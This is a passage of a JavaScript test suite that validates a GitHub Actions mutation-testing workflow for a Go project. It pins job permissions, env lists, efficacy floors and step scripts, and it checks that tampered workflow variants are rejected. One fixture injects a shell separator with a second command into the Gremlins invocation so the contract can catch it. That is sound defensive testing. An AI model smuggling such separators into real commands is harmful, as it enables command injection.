// shutdown signal by taking the whole advisory measurement down with it.
// This job is deliberately separate, deliberately without setup-go or
// Gremlins, and deliberately read-only: it only assembles rows the matrix
// legs already computed.
function assertAdvisorySummaryJob(source) {
  const summary = jobBlock(
    source,
    "mutation-advisory-summary",
    "the advisory summary job is missing",
  );

  assert.match(
    summary,
    /^ {4}needs: mutation-advisory$/mu,
    "the advisory summary job must need mutation-advisory",
  );
  assert.match(
    summary,
    /^ {4}if: always\(\) && inputs\.packages == ''$/mu,
    "the advisory summary job must run even if a leg failed, and skip a scoped run",
  );

  const permissionsMatch = summary.match(/^ {4}permissions:\n((?: {6}.+\n)+)/mu);
  assert.ok(permissionsMatch, "the advisory summary job must declare its own permissions");
  const permissionsLines = permissionsMatch[1].split("\n").filter((line) => line.length > 0);
  assert.ok(
    permissionsLines.length === 1 && permissionsLines[0] === "      contents: read",
    "the advisory summary job's permissions must be exactly contents: read",
  );

  const code = stripComments(summary);
  for (const forbidden of [
    "actions/setup-go",
    "gremlins unleash",
    "gremlins install",
    "go install",
  ]) {
    assert.doesNotMatch(
      code,
      new RegExp(escapeForRegExp(forbidden), "u"),
      `the advisory summary job must not run '${forbidden}'; it only assembles rows the legs already computed`,
    );
  }

  assert.match(
    summary,
    /^ {10}pattern: mutation-advisory-\*-\$\{\{ github\.run_id \}\}$/mu,
    "the advisory summary job must download every leg's rows artifact",
  );
  assert.match(
    summary,
    /GITHUB_STEP_SUMMARY/u,
    "the advisory summary job must publish the combined table",
  );

  // `cat rows/*/... || true` is silent about a group whose leg was killed
  // before it could upload (PW-6.8's own comment on the matrix above
  // documents the runner's CPU-shutdown signal doing exactly that), so the
  // table would render as complete with one group's packages simply absent.
  // This job's own env has to carry every group and package the advisory
  // matrix declares, duplicated rather than read from the matrix's context
  // because this job runs after it and has none, and it has to match
  // advisoryGroupPackages above exactly or a renamed or dropped group here
  // would go unnoticed by both this check and the summary it renders.
  const envMatch = summary.match(/^ {10}ADVISORY_GROUP_PACKAGES: \|\n((?: {12}.+\n)+)/mu);
  assert.ok(envMatch, "the advisory summary job must declare ADVISORY_GROUP_PACKAGES");
  const declaredPairs = envMatch[1]
    .split("\n")
    .filter((line) => line.length > 0)
    .map((line) => line.slice("            ".length));
  const expectedPairs = [];
  for (const [group, packages] of advisoryGroupPackages) {
    for (const pkg of packages) {
      expectedPairs.push(`${group}|${pkg}`);
    }
  }
  if (JSON.stringify(declaredPairs) !== JSON.stringify(expectedPairs)) {
    throw new Error(
      "the advisory summary job's ADVISORY_GROUP_PACKAGES must match the advisory matrix's own groups and packages exactly",
    );
  }

  // PW-6.8: ADVISORY_GROUP_FLOORS mirrors the matrix.include `floor:` field
  // the same way ADVISORY_GROUP_PACKAGES mirrors its packages, and for the
  // same reason: this job runs after the matrix and has no context left to
  // read it from.
  const floorsEnvMatch = summary.match(/^ {10}ADVISORY_GROUP_FLOORS: \|\n((?: {12}.+\n)+)/mu);
  assert.ok(floorsEnvMatch, "the advisory summary job must declare ADVISORY_GROUP_FLOORS");
  const declaredFloorPairs = floorsEnvMatch[1]
    .split("\n")
    .filter((line) => line.length > 0)
    .map((line) => line.slice("            ".length));
  const expectedFloorPairs = [...advisoryGroupFloors].map(([group, floor]) => `${group}|${floor}`);
  if (JSON.stringify(declaredFloorPairs) !== JSON.stringify(expectedFloorPairs)) {
    throw new Error(
      "the advisory summary job's ADVISORY_GROUP_FLOORS must match the advisory matrix's own floors exactly",
    );
  }

  // The sums this job compares against ADVISORY_GROUP_FLOORS come from rows
  // the legs already wrote; this job must never re-measure, and a miss must
  // warn rather than fail (the mutation-gate.sh pattern is for the gating
  // job, not this one).
  assert.doesNotMatch(
    summary,
    /mutation-gate\.sh/u,
    "the advisory summary job must not call the gate, or it stops being advisory",
  );
  assert.match(
    summary,
    /::warning::advisory group \$\{group\} measured \$\{efficacy\}% efficacy on the 6 extra mutators, below its floor of \$\{floor\}%/u,
    "the advisory summary job must warn when a leg's efficacy is below its measured floor",
  );

  assert.match(
    summary,
    /^ {10}if \[ "\$\{#missing_groups\[@\]\}" -gt 0 \]; then$/mu,
    "the advisory summary job must fail when a group's leg never uploaded",
  );
  assert.match(
    summary,
    /^ {12}exit 1$/mu,
    "the advisory summary job must exit non-zero when a group is missing",
  );

  // The `mutation-gate.sh` check above catches a re-measure-and-gate rewrite,
  // but pinning only the run: scalar leaves every OTHER key on the step
  // unchecked: `if: false`, `continue-on-error: true`, or a `shell:`
  // override all pass with an identical, correct-looking body, since none
  // of them touch the text this test used to compare. Pin the step's
  // ENTIRE block instead -- the `- name:` line through env:, run:, and
  // anything else it carries -- so an added or changed key anywhere on the
  // step fails the same way a rewritten script line does.
  const expectedSummaryStepLines = [
    "      - name: Combine and publish the advisory table",
    "        env:",
    "          # One line per package in the mutation-advisory matrix above,",
    "          # group|package, so a leg that produced no artifact still gets an",
    "          # explicit row instead of silently vanishing from the table.",
    "          # scripts/mutation-config.test.mjs cross-checks this list against",
    "          # that matrix's own groups and packages.",
    "          ADVISORY_GROUP_PACKAGES: |",
    "            server|./internal/server",
    "            edge|./internal/edge",
    "            generic|./internal/generic",
    "            misc-a|./internal/adapter",
    "            misc-a|./internal/adapter/drydock",
    "            misc-a|./internal/auth",
    "            misc-a|./internal/audit",
    "            misc-a|./internal/ops",
    "            misc-b|./internal/docker",
    "            misc-b|./internal/mcp",
    "            misc-b|./internal/metrics",
    "            docker-compose|./internal/docker",
    "            docker-compose-txn|./internal/docker",
    "            docker-compose-runtime|./internal/docker",
    "            misc-c|./cmd/portwing",
    "            misc-c|./internal/banner",
    "            misc-c|./internal/config",
    "            misc-c|./internal/log",
    "            misc-c|./internal/pool",
    "            misc-c|./internal/protocol",
    "            sandbox|./internal/sandbox",
    "          # PW-6.8: one line per advisory leg, group|floor, mirroring the",
    "          # matrix.include `floor:` field above. Duplicated for the same",
    "          # reason ADVISORY_GROUP_PACKAGES is: this job runs after the",
    "          # matrix and has no context left to read it from.",
    "          # scripts/mutation-config.test.mjs cross-checks this against the",
    "          # advisory matrix's own floors.",
    "          ADVISORY_GROUP_FLOORS: |",
    "            server|93",
    "            edge|80",
    "            generic|81",
    "            misc-a|92",
    "            misc-b|92",
    "            docker-compose|0",
    "            docker-compose-txn|0",
    "            docker-compose-runtime|0",
    "            misc-c|90",
    "            sandbox|0",
    "        run: |",
    "          set -euo pipefail",
    "",
    "          # A leg killed before it could upload (the runner's CPU shutdown",
    "          # signal, PW-6.8's own comment above) leaves no rows file for its",
    "          # group, and `cat ... || true` below would read that silently: the",
    "          # summary renders as complete with one group just missing. Every",
    "          # expected group is checked here, and each package in a missing",
    "          # group gets an explicit row instead of vanishing.",
    "          declare -A group_present=()",
    "          missing_groups=()",
    "          missing_headline_rows=()",
    "          missing_mutator_rows=()",
    "",
    "          while IFS='|' read -r group package; do",
    '            [ -n "${group}" ] || continue',
    '            if [ -z "${group_present[${group}]:-}" ]; then',
    '              if compgen -G "rows/mutation-advisory-${group}-${GITHUB_RUN_ID}/mutation-advisory-headline.txt" >/dev/null; then',
    '                group_present[${group}]="yes"',
    "              else",
    '                group_present[${group}]="no"',
    '                missing_groups+=("${group}")',
    "              fi",
    "            fi",
    '            if [ "${group_present[${group}]}" = "no" ]; then',
    '              missing_headline_rows+=("| \\`${package}\\` | missing (leg produced no artifact) | | | | |")',
    '              missing_mutator_rows+=("| \\`${package}\\` | missing | missing | missing | missing | missing | missing |")',
    "            fi",
    '          done <<<"${ADVISORY_GROUP_PACKAGES}"',
    "",
    "          # PW-6.8: each present leg's headline rows already carry killed and",
    "          # lived per package (this job never re-runs Gremlins); this sums",
    "          # them per group and compares the sum's efficacy on the 6 extra",
    "          # mutators against the floor measured in run 33901506579. A miss is",
    "          # a ::warning::, never a failing exit: this job stays advisory the",
    "          # same way the legs above do, and the missing-group check below is",
    "          # the only thing in this job allowed to fail it.",
    "          while IFS='|' read -r group floor; do",
    '            [ -n "${group}" ] || continue',
    '            [ "${group_present[${group}]:-no}" = "yes" ] || continue',
    "            killed_sum=0",
    "            lived_sum=0",
    "            while IFS='|' read -r _ _ killed lived _ _; do",
    '              killed="${killed// /}"',
    '              lived="${lived// /}"',
    "              case \"${killed}\" in ''|*[!0-9]*) continue ;; esac",
    "              case \"${lived}\" in ''|*[!0-9]*) continue ;; esac",
    "              killed_sum=$((killed_sum + killed))",
    "              lived_sum=$((lived_sum + lived))",
    "            done < <(sed 's/^|//;s/|$//' rows/mutation-advisory-\"${group}-${GITHUB_RUN_ID}\"/mutation-advisory-headline.txt)",
    "            total=$((killed_sum + lived_sum))",
    '            if [ "${total}" -gt 0 ]; then',
    '              efficacy="$(awk -v k="${killed_sum}" -v t="${total}" \'BEGIN { printf "%.2f", (k / t) * 100 }\')"',
    '              if awk -v e="${efficacy}" -v f="${floor}" \'BEGIN { exit !(e < f) }\'; then',
    '                echo "::warning::advisory group ${group} measured ${efficacy}% efficacy on the 6 extra mutators, below its floor of ${floor}%"',
    "              fi",
    "            fi",
    '          done <<<"${ADVISORY_GROUP_FLOORS}"',
    "",
    "          {",
    '            echo "### Mutation advisory: Gremlins\' default-disabled mutators"',
    '            echo ""',
    '            echo "Advisory. These numbers gate nothing. Each leg runs ONLY the 6"',
    '            echo "mutator types Gremlins disables by default; the gating matrix above"',
    '            echo "already measures the 5 it enables, so efficacy here is efficacy"',
    '            echo "against those 6 extra mutators alone, not against the gating floor."',
    '            echo ""',
    '            echo "| Package | Extra mutants | Killed | Lived | Not covered | Efficacy on extra mutators |"',
    '            echo "|---|---|---|---|---|---|"',
    "            cat rows/*/mutation-advisory-headline.txt 2>/dev/null || true",
    '            if [ "${#missing_headline_rows[@]}" -gt 0 ]; then',
    "              printf '%s\\n' \"${missing_headline_rows[@]}\"",
    "            fi",
    '            echo ""',
    '            echo "Mutants discovered per advisory mutator type:"',
    '            echo ""',
    '            echo "| Package | invert-logical | invert-bitwise | invert-bwassign | invert-assignments | invert-loopctrl | remove-self-assignments |"',
    '            echo "|---|---|---|---|---|---|---|"',
    "            cat rows/*/mutation-advisory-mutators.txt 2>/dev/null || true",
    '            if [ "${#missing_mutator_rows[@]}" -gt 0 ]; then',
    "              printf '%s\\n' \"${missing_mutator_rows[@]}\"",
    "            fi",
    '          } >>"$GITHUB_STEP_SUMMARY"',
    "",
    "          # A missing group is the same green-means-nothing failure PW-6.1",
    "          # was about: this job runs nothing but the download and the render,",
    "          # so failing it here is safe and is the only place left that can",
    "          # notice a leg never uploaded.",
    '          if [ "${#missing_groups[@]}" -gt 0 ]; then',
    '            echo "::error::advisory legs produced no artifact for group(s): ${missing_groups[*]}" >&2',
    "            exit 1",
    "          fi",
  ];
  const summaryStepLines = stepBlockLines(
    summary,
    "Combine and publish the advisory table",
    "the advisory summary job must have a 'Combine and publish the advisory table' step",
  );

  // A step count is cheap, exact, and independent of stepBlockLines' own
  // by-name pin above: an appended step counts as a `      - ` list item
  // under `steps:` whether or not it carries a `- name:` key at all, so an
  // anonymous `- run:` item spliced in after the pinned step (where the
  // by-name pin's own "no next step" fallback would otherwise fold it
  // straight into the pinned step's own line count) trips this with its
  // own message first. The decoy-shadow check above still fires first for
  // a same-named decoy, since that throws inside stepBlockLines itself
  // before this line is ever reached.
  const stepCount = (summary.match(/^ {6}- /gmu) ?? []).length;
  assert.ok(
    stepCount === 3,
    `the advisory summary job must have exactly 3 steps, found ${stepCount}`,
  );

  assert.ok(
    summaryStepLines.length === expectedSummaryStepLines.length,
    `the advisory summary job's "Combine and publish the advisory table" step must have exactly ${expectedSummaryStepLines.length} lines, found ${summaryStepLines.length}`,
  );
  for (const [i, actualLine] of summaryStepLines.entries()) {
    assert.ok(
      actualLine === expectedSummaryStepLines[i],
      `the advisory summary job's "Combine and publish the advisory table" step must match the pinned script exactly, or the wrapping, duplication, or splicing that a region check misses goes unnoticed; line ${i + 1} must be ${JSON.stringify(expectedSummaryStepLines[i])}, found ${JSON.stringify(actualLine)}`,
    );
  }

  // Defense in depth alongside the whole-step pin above: even if a rewrite
  // somehow left this step's own line count and text alone, a second copy
  // of the floor-compare loop spliced in anywhere else in the workflow
  // would still get a vote no test here is watching for. The header is
  // distinctive enough (no other loop in this file reads a bare
  // "group|floor" pair) that "exactly once in the whole file" is a cheap,
  // independent guard against that.
  const floorLoopHeaderMatches =
    source.match(/^ {10}while IFS='\|' read -r group floor; do$/gmu) ?? [];
  assert.ok(
    floorLoopHeaderMatches.length === 1,
    `the floor-compare loop header must appear exactly once in the workflow, found ${floorLoopHeaderMatches.length}`,
  );
}

// PW-2.5. The mutation-survivors record script (scripts/ci/mutation-survivors-record.sh)
// needs the same name|package set the gating matrix declares, duplicated
// here for the same reason ADVISORY_GROUP_PACKAGES is duplicated in the
// advisory summary job above: the history job runs after the matrix and has
// no access to its context. A package added to the matrix without a
// matching MUTATION_PACKAGES line would silently record "missing" forever
// instead of failing this check.
function assertMutationSurvivorsRecordStep(source, entries) {
  const history = jobBlock(source, "history", "the history job is missing");

  const envMatch = history.match(/^ {10}MUTATION_PACKAGES: \|\n((?: {12}.+\n)+)/mu);
  assert.ok(envMatch, "the history job must declare MUTATION_PACKAGES");
  const declaredPairs = envMatch[1]
    .split("\n")
    .filter((line) => line.length > 0)
    .map((line) => line.slice("            ".length));
  const expectedPairs = entries.map((entry) => `${entry.name}|${entry.package}`);
  if (JSON.stringify(declaredPairs) !== JSON.stringify(expectedPairs)) {
    throw new Error(
      "the history job's MUTATION_PACKAGES must match the gating matrix's own name|package set exactly",
    );
  }

  assert.match(
    history,
    /scripts\/ci\/mutation-survivors-record\.sh records advisory \. mutation-packages\.txt/u,
    "the history job must run the survivor identity record script over both artifact downloads",
  );
}

// MUT-SANDBOX: a workflow_dispatch `packages` input narrows the run to the
// listed directories so a package can be measured on a branch. A scoped run
// has to stay out of the quality history, which the `history` job writes and
// the ratchet reads, so every path that records one is gated on the input
// being empty as well as on the event.
const scopedGate = "inputs.packages == ''";
const mutationConcurrencyScope = "-${{ inputs.packages == '' && 'full' || 'scoped' }}";

function scopeStepScript(source) {
  const scope = jobBlock(source, "scope", "the scope job is missing");
  const lines = stepBlockLines(
    scope,
    "Resolve the packages to measure",
    "the scope job must resolve the packages to measure",
  );
  const runAt = lines.indexOf("        run: |");
  assert.notEqual(runAt, -1, "the scope step must have a run block");
  return lines
    .slice(runAt + 1)
    .map((line) => line.slice(10))
    .join("\n");
}

function assertScopedDispatch(source, entries) {
  assert.ok(
    source.includes(
      `\nconcurrency:\n  group: mutation-testing-\${{ github.workflow }}-\${{ github.ref }}${mutationConcurrencyScope}\n`,
    ),
    "scoped dispatches must have a separate concurrency group",
  );
  const dispatch = source.match(/^ {2}workflow_dispatch:\n((?: {4}.*\n| *\n)+)/mu);
  assert.ok(dispatch, "workflow_dispatch must declare inputs");
  assert.match(
    dispatch[1],
    /^ {6}packages:\n(?: {8}.+\n)*? {8}type: string\n(?: {8}.+\n)*? {8}default: ''$/mu,
    "workflow_dispatch must declare a string `packages` input that defaults to empty",
  );

  const scope = jobBlock(source, "scope", "the scope job is missing");
  assert.match(scope, /^ {6}selected: \$\{\{ steps\.scope\.outputs\.selected \}\}$/mu);
  assert.match(scope, /^ {10}REQUESTED_PACKAGES: \$\{\{ inputs\.packages \}\}$/mu);
  // The input reaches the script through env only, never interpolated.
  assert.doesNotMatch(
    runStepBodies(scope),
    /\$\{\{/u,
    "the scope script must read the input from its environment, not interpolate it",
  );
  const envMatch = scope.match(/^ {10}MUTATION_PACKAGES: \|\n((?: {12}.+\n)+)/mu);
  assert.ok(envMatch, "the scope job must declare MUTATION_PACKAGES");
  const declaredPairs = envMatch[1]
    .split("\n")
    .filter((line) => line.length > 0)
    .map((line) => line.slice("            ".length));
  if (
    JSON.stringify(declaredPairs) !==
    JSON.stringify(entries.map((entry) => `${entry.name}|${entry.package}`))
  ) {
    throw new Error(
      "the scope job's MUTATION_PACKAGES must match the gating matrix's own name|package set exactly",
    );
  }

  const gremlins = jobBlock(source, "gremlins", "the gremlins job is missing");
  assert.match(gremlins, /^ {4}needs: scope$/mu, "the gremlins job must wait for the scope job");
  assert.match(
    gremlins,
    /^ {6}IN_SCOPE: \$\{\{ needs\.scope\.outputs\.selected == 'all' \|\| contains\(needs\.scope\.outputs\.selected, format\('\|\{0\}\|', matrix\.package\)\) \}\}$/mu,
    "the gremlins job must derive IN_SCOPE from the scope job's selection",
  );
  // Every step but the history pair skips an unselected leg, and the pair
  // skips a scoped run outright.
  const steps = gremlins.split(/^ {6}- name: /mu).slice(1);
  assert.ok(steps.length > 0);
  for (const step of steps) {
    const name = step.split("\n")[0];
    const condition = step.match(/^ {8}if: (.+)$/mu)?.[1] ?? "";
    if (
      name === "Record this package for the quality history" ||
      name === "Upload the quality history record"
    ) {
      assert.ok(condition.endsWith(` && ${scopedGate}`), `${name} must skip a scoped run`);
    } else {
      assert.ok(
        condition.includes("env.IN_SCOPE == 'true'"),
        `${name} must skip an unselected leg`,
      );
    }
  }

  const eventGate =
    "always() && (github.event_name == 'schedule' || github.event_name == 'workflow_dispatch')";
  for (const stepName of [
    "Record this package for the quality history",
    "Upload the quality history record",
  ]) {
    assert.ok(
      stepBlockLines(gremlins, stepName, `${stepName} is missing`).includes(
        `        if: ${eventGate} && ${scopedGate}`,
      ),
      `${stepName} must be gated on the event and on an empty packages input`,
    );
  }
  for (const jobName of ["history", "ratchet"]) {
    assert.match(
      jobBlock(source, jobName, `the ${jobName} job is missing`),
      new RegExp(`^ {4}if: ${escapeForRegExp(`${eventGate} && ${scopedGate}`)}$`, "mu"),
      `the ${jobName} job must not run for a scoped dispatch`,
    );
  }
  assert.match(
    jobBlock(source, "mutation-advisory", "the advisory mutator job is missing"),
    new RegExp(`^ {4}if: ${escapeForRegExp(scopedGate)}$`, "mu"),
    "the advisory mutators must not run for a scoped dispatch",
  );
}

function runScopeStep(source, requested) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mutation-scope-"));
  try {
    const entries = matrixEntries(source);
    const output = path.join(dir, "output");
    const summary = path.join(dir, "summary");
    fs.writeFileSync(output, "");
    fs.writeFileSync(summary, "");
    const result = spawnSync("bash", ["-c", scopeStepScript(source)], {
      encoding: "utf8",
      env: {
        PATH: process.env.PATH,
        REQUESTED_PACKAGES: requested,
        MUTATION_PACKAGES: `${entries.map((entry) => `${entry.name}|${entry.package}`).join("\n")}\n`,
        GITHUB_OUTPUT: output,
        GITHUB_STEP_SUMMARY: summary,
      },
    });
    return { ...result, output: fs.readFileSync(output, "utf8") };
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

// Gremlins reads .gremlins.yaml from the Go module root and the working
// directory. One at the repo root would change the mutator set every gating job
// measures against, invalidating all 16 floors without touching the workflow.
// That is why the advisory mutators are command-line flags on one job.
function assertNoRootGremlinsConfig(exists) {
  for (const name of [".gremlins.yaml", ".gremlins.yml"]) {
    if (exists(name)) {
      throw new Error(`a repo-root ${name} would change every gating floor's mutator set`);
    }
  }
}

function escapeForRegExp(value) {
  return value.replaceAll(/[.*+?^${}()|[\]\\]/gu, "\\$&");
}

// Ends only at the next top-level job key, never at a bare 2-space comment:
// a "  # note" line planted INSIDE this job's own step list used to match
// the comment branch of the old regex and truncate the slice right there,
// so a step appended after that comment ran in CI but was invisible to
// every assertion below, including the exact-once step-name check. Every
// job in this file is followed by that next job's own leading doc-comment
// block (2-space `#` lines) before its key, so trimming still has to
// happen -- just from the true END of the slice only, popping trailing
// blank/comment lines one at a time, never scanning into the middle. An
// injected comment with real step content after it is real content sitting
// before that trailing run, so the loop below stops at it and the content
// stays in the slice.
function jobBlock(source, jobName, missingMessage) {
  const start = source.indexOf(`  ${jobName}:\n`);
  assert.notEqual(start, -1, missingMessage);
  const rest = source.slice(start + 1);
  const next = rest.search(/^ {2}[a-z][a-z0-9-]*:/mu);
  const end = next === -1 ? source.length : start + 1 + next;
  const lines = source.slice(start, end).split("\n");
  while (
    lines.length > 0 &&
    (lines[lines.length - 1] === "" || /^ {2}#/u.test(lines[lines.length - 1]))
  ) {
    lines.pop();
  }
  return `${lines.join("\n")}\n`;
}

// PW-6.1: a gate nobody proves can fail is the defect being fixed. The canary
// job runs the real binary and asserts both directions, so a future change
// that neuters the gate turns this workflow red instead of quietly green.
function assertCanaryJob(source) {
  const canary = canaryJob(source);
  assert.doesNotMatch(canary, /^ {4}continue-on-error:/mu, "the canary must block");
  assert.doesNotMatch(canary, /^ {8}continue-on-error:/mu, "the canary must block");
  assert.match(
    canary,
    /^ {10}if \.\/scripts\/ci\/mutation-gate\.sh canary-report\.json 101 101; then$/mu,
    "the canary must assert an unreachable floor is rejected",
  );
  assert.match(
    canary,
    /^ {10}\.\/scripts\/ci\/mutation-gate\.sh canary-report\.json 0 0$/mu,
    "the canary must assert a reachable floor is still accepted",
  );
  assert.match(
    canary,
    /^ {10}if \.\/scripts\/ci\/mutation-gate\.sh no-such-report\.json 0 0; then$/mu,
    "the canary must assert a missing report is rejected",
  );
  assert.match(
    canary,
    /^ {12}--timeout-coefficient 40 \\$/mu,
    "the canary runs pool, so it needs pool's timeout coefficient",
  );
}

function canaryJob(source) {
  const start = source.indexOf("  gate-canary:\n");
  assert.notEqual(start, -1, "the mutation gate canary job is missing");
  return source.slice(start);
}

function mutationRunStep(source) {
  const start = source.indexOf("      - name: Run Gremlins mutation testing");
  const end = source.indexOf("\n      - name: ", start + 1);
  assert.notEqual(start, -1, "Gremlins step is missing");
  assert.notEqual(end, -1, "Gremlins step boundary is missing");
  return source.slice(start, end);
}

const matrixEfficacy = "$" + "{{ matrix.efficacy }}";
const matrixMcover = "$" + "{{ matrix.mcover }}";
const matrixZeroMutants = "$" + "{{ matrix.zero_mutants || false }}";
const advisoryMutants = "$" + "{advisory_mutants}";
const advisoryFlagsExpansion = "$" + "{advisory_flags[@]}";
const coefficientArgsExpansion = "$" + '{coefficient_args[@]+"$' + '{coefficient_args[@]}"}';
const expressionTrue = "$" + "{{ true }}";
const matrixGroup = "$" + "{{ matrix.group }}";
const githubRunId = "$" + "{{ github.run_id }}";
const advisoryReportVar = "$" + "{report}";
const advisoryNameVar = "$" + "{name}";
const advisoryPackageVar = "$" + "{package}";
const missingGroupsCount = "$" + "{#missing_groups[@]}";
const missingGroupsList = "$" + "{missing_groups[*]}";
const advisoryMutantCountVar = "$" + "{mutant_count}";
const killedPlusLived = "$" + "((killed + lived))";
const killedPlusLivedPlusNotCovered = "$" + "((killed + lived + not_covered))";
const advisoryUnmeasuredGuard = `if [ "${advisoryMutantCountVar}" -gt 0 ] && [ "${killedPlusLived}" -eq 0 ]; then`;

function assertMutationFailure(source, expectedMessage, expectedPackages) {
  assert.throws(
    () => assertMutationWorkflow(source, expectedPackages),
    (error) => {
      assert.equal(error.message, expectedMessage);
      return true;
    },
  );
}

test("mutation workflow covers production packages with numeric ratchets", () => {
  assertMutationWorkflow(workflow);
});

test("mutation contract rejects returning the measured log package to zero-mutant mode", () => {
  const stale = workflow.replace(
    /(- name: log\n +package: \.\/internal\/log\n)(?: +#[^\n]*\n)* +zero_mutants: false\n +efficacy: 100\n +mcover: 100/u,
    "$1            zero_mutants: true",
  );
  assert.notEqual(stale, workflow, "fixture must restore the stale zero-mutant declaration");
  assert.throws(
    () => assertMutationWorkflow(stale),
    /a package with measured floors cannot use the zero-mutant exception/u,
  );
});

test("mutation contract rejects a missing package", () => {
  assertMutationFailure(
    workflow.replace(
      "            package: ./internal/pool\n",
      "            package: ./internal/missing\n",
    ),
    "every real production package must appear exactly once",
  );
});

test("mutation contract requires internal/ops in the gating matrix", () => {
  assertMutationFailure(
    workflow
      .replace("ops|./internal/ops", "ops|./internal/missing")
      .replace("package: ./internal/ops", "package: ./internal/missing"),
    "every real production package must appear exactly once",
  );
});

test("mutation contract rejects an undiscovered production package", () => {
  assertMutationFailure(workflow, "every real production package must appear exactly once", [
    ...productionPackagePaths(),
    "internal/future",
  ]);
});

test("mutation contract rejects a missing numeric floor", () => {
  assertMutationFailure(
    workflow.replace("            efficacy: 91.77\n", ""),
    "auth is missing efficacy",
  );
});

test("mutation contract rejects a weakened numeric floor", () => {
  assertMutationFailure(
    workflow.replace("            efficacy: 91.77\n", "            efficacy: 0\n"),
    "auth efficacy floor is weakened",
  );
});

test("mutation contract rejects swallowed Gremlins failures", () => {
  assertMutationFailure(
    workflow.replace(
      mutationRunStep(workflow),
      mutationRunStep(workflow).replace("set -euo pipefail", "set -e"),
    ),
    "the report pipeline must preserve Gremlins failures",
  );
});

for (const value of ["true", expressionTrue]) {
  test(`mutation contract rejects step-level continue-on-error: ${value}`, () => {
    // Anchored on the step's name line alone, not on the name plus whatever
    // key currently follows it. The step gained an `id:` for PW-5.5, and a
    // two-line anchor turned into a no-op replace: the unmodified workflow
    // then passed the contract, assert.throws saw no exception, and the
    // failure read as "the contract stopped rejecting continue-on-error"
    // rather than "the fixture stopped being built".
    const source = workflow.replace(
      "      - name: Run Gremlins mutation testing\n",
      `      - name: Run Gremlins mutation testing\n        continue-on-error: ${value}\n`,
    );
    assertMutationFailure(source, "Gremlins failures must not be ignored at step level");
  });
}

test("mutation contract rejects a duplicate command package", () => {
  const source = workflow.replace(
    "          # internal/banner/gen is generator-only and has no mutation target.",
    "          - name: portwing-duplicate\n            package: ./cmd/portwing\n            efficacy: 100\n            mcover: 100\n          # internal/banner/gen is generator-only and has no mutation target.",
  );
  assertMutationFailure(source, "every real production package must appear exactly once");
});

test("mutation contract rejects a machine-readable report the gate cannot read", () => {
  const source = workflow.replace(
    "              --output mutation-report.json \\\n",
    "              # --output mutation-report.json \\\n",
  );
  assertMutationFailure(source, "Gremlins executable unleash command is malformed");
});

test("mutation contract rejects a shell separator before the package argument", () => {
  const source = workflow.replace(
    '            gremlins unleash --tags="" \\\n',
    '            gremlins unleash --tags="" \\\n              ; printf "%s\\n" \\\n',
  );
  assertMutationFailure(source, "Gremlins executable unleash command is malformed");
});

// PW-6.1's actual defect: Gremlins' own --threshold-efficacy/--threshold-mcover
// exit 0 no matter what the package measured, so a workflow that passes them
// and nothing else is not gating. These four tests are what "the gate can
// never fail" looks like from the config side.
test("mutation contract rejects a commented-out gate invocation", () => {
  const source = workflow.replace(
    `            ./scripts/ci/mutation-gate.sh mutation-report.json "${matrixEfficacy}" "${matrixMcover}"`,
    `            # ./scripts/ci/mutation-gate.sh mutation-report.json "${matrixEfficacy}" "${matrixMcover}"`,
  );
  assertMutationFailure(
    source,
    "the mutation floors must be enforced by scripts/ci/mutation-gate.sh",
  );
});

test("mutation contract rejects a gate invocation whose status is swallowed", () => {
  const source = workflow.replace(
    `            ./scripts/ci/mutation-gate.sh mutation-report.json "${matrixEfficacy}" "${matrixMcover}"`,
    `            ./scripts/ci/mutation-gate.sh mutation-report.json "${matrixEfficacy}" "${matrixMcover}" || true`,
  );
  assertMutationFailure(
    source,
    "the mutation floors must be enforced by scripts/ci/mutation-gate.sh",
  );
});

test("mutation contract rejects a gate invocation moved to a later step", () => {
  const source = workflow
    .replace(
      `            ./scripts/ci/mutation-gate.sh mutation-report.json "${matrixEfficacy}" "${matrixMcover}"\n`,
      "",
    )
    .replace(
      "      - name: Summarize\n        if: always() && env.IN_SCOPE == 'true'",
      `      - name: Summarize\n        run: ./scripts/ci/mutation-gate.sh mutation-report.json "${matrixEfficacy}" "${matrixMcover}"\n        if: always() && env.IN_SCOPE == 'true'`,
    );
  assertMutationFailure(
    source,
    "the mutation floors must be enforced by scripts/ci/mutation-gate.sh",
  );
});

test("mutation contract rejects threshold flags inserted into the unleash command", () => {
  const source = workflow.replace(
    "              --output mutation-report.json \\\n",
    `              --output mutation-report.json \\\n              --threshold-efficacy "${matrixEfficacy}" \\\n              --threshold-mcover "${matrixMcover}" \\\n`,
  );
  assertMutationFailure(source, "Gremlins executable unleash command is malformed");
});

test("mutation contract rejects a return to Gremlins' inert threshold flags", () => {
  const source = workflow.replace(
    `          if [ "${matrixZeroMutants}" = "true" ]; then`,
    `          gremlins_args+=(--threshold-efficacy "${matrixEfficacy}")\n` +
      `          gremlins_args+=(--threshold-mcover "${matrixMcover}")\n` +
      `          if [ "${matrixZeroMutants}" = "true" ]; then`,
  );
  assertMutationFailure(source, "Gremlins' own threshold flags are inert and must not be trusted");
});

test("mutation contract rejects a dropped pool timeout coefficient", () => {
  const source = workflow.replace("            timeout_coefficient: 40\n", "");
  assertMutationFailure(source, "pool needs its timeout coefficient");
});

test("mutation contract rejects a dropped protocol timeout coefficient", () => {
  const source = workflow.replace(
    "            timeout_coefficient: 40\n            efficacy: 100\n",
    "            efficacy: 100\n",
  );
  assertMutationFailure(source, "protocol needs its timeout coefficient");
});

test("mutation contract rejects a canary that can flake on the timeout cliff", () => {
  const source = workflow.replace("            --timeout-coefficient 40 \\\n", "");
  assertMutationFailure(source, "the canary runs pool, so it needs pool's timeout coefficient");
});

test("mutation contract rejects a missing canary job", () => {
  const source = workflow.replace("  gate-canary:\n", "  gate-canary-disabled:\n");
  assertMutationFailure(source, "the mutation gate canary job is missing");
});

test("mutation contract rejects a canary that never proves the gate can fail", () => {
  const source = workflow.replace(
    "          if ./scripts/ci/mutation-gate.sh canary-report.json 101 101; then",
    "          if ./scripts/ci/mutation-gate.sh canary-report.json 0 0; then",
  );
  assertMutationFailure(source, "the canary must assert an unreachable floor is rejected");
});

test("mutation contract rejects a non-blocking canary", () => {
  const source = workflow.replace(
    "      - name: Prove the mutation gate still fails below a floor\n        shell: bash",
    "      - name: Prove the mutation gate still fails below a floor\n        continue-on-error: true\n        shell: bash",
  );
  assertMutationFailure(source, "the canary must block");
});

test("mutation contract rejects a dead zero-mutant branch decoy", () => {
  const source = workflow.replace(
    `          if [ "${matrixZeroMutants}" = "true" ]; then`,
    "          if false; then",
  );
